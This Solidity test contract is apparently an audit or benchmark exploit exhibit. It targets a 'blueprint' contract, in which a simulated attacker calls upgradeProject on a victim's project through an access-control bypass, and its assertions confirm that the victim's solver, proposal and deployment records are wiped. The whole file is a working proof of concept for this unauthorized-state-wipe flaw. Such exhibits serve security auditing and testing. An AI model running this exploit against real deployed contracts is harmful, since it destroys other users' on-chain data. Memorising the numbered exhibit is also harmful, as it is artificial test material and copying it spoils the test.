// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_234_L02_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA77AC4);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 projId = keccak256("victim-project-1");
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projId, "proposal", address(0), "https://srv", address(mockToken)
        );

        (, , bytes32[] memory depBefore) = blueprint.getProjectInfo(projId);
        assertGt(depBefore.length, 0, "no deployment before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projId);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 propAfter, bytes32[] memory depAfter) =
            blueprint.getProjectInfo(projId);
        assertEq(solverAfter, address(0), "solver not wiped");
        assertEq(propAfter, bytes32(0), "proposal not wiped");
        assertEq(depAfter.length, 0, "deployment not wiped");
    }
}
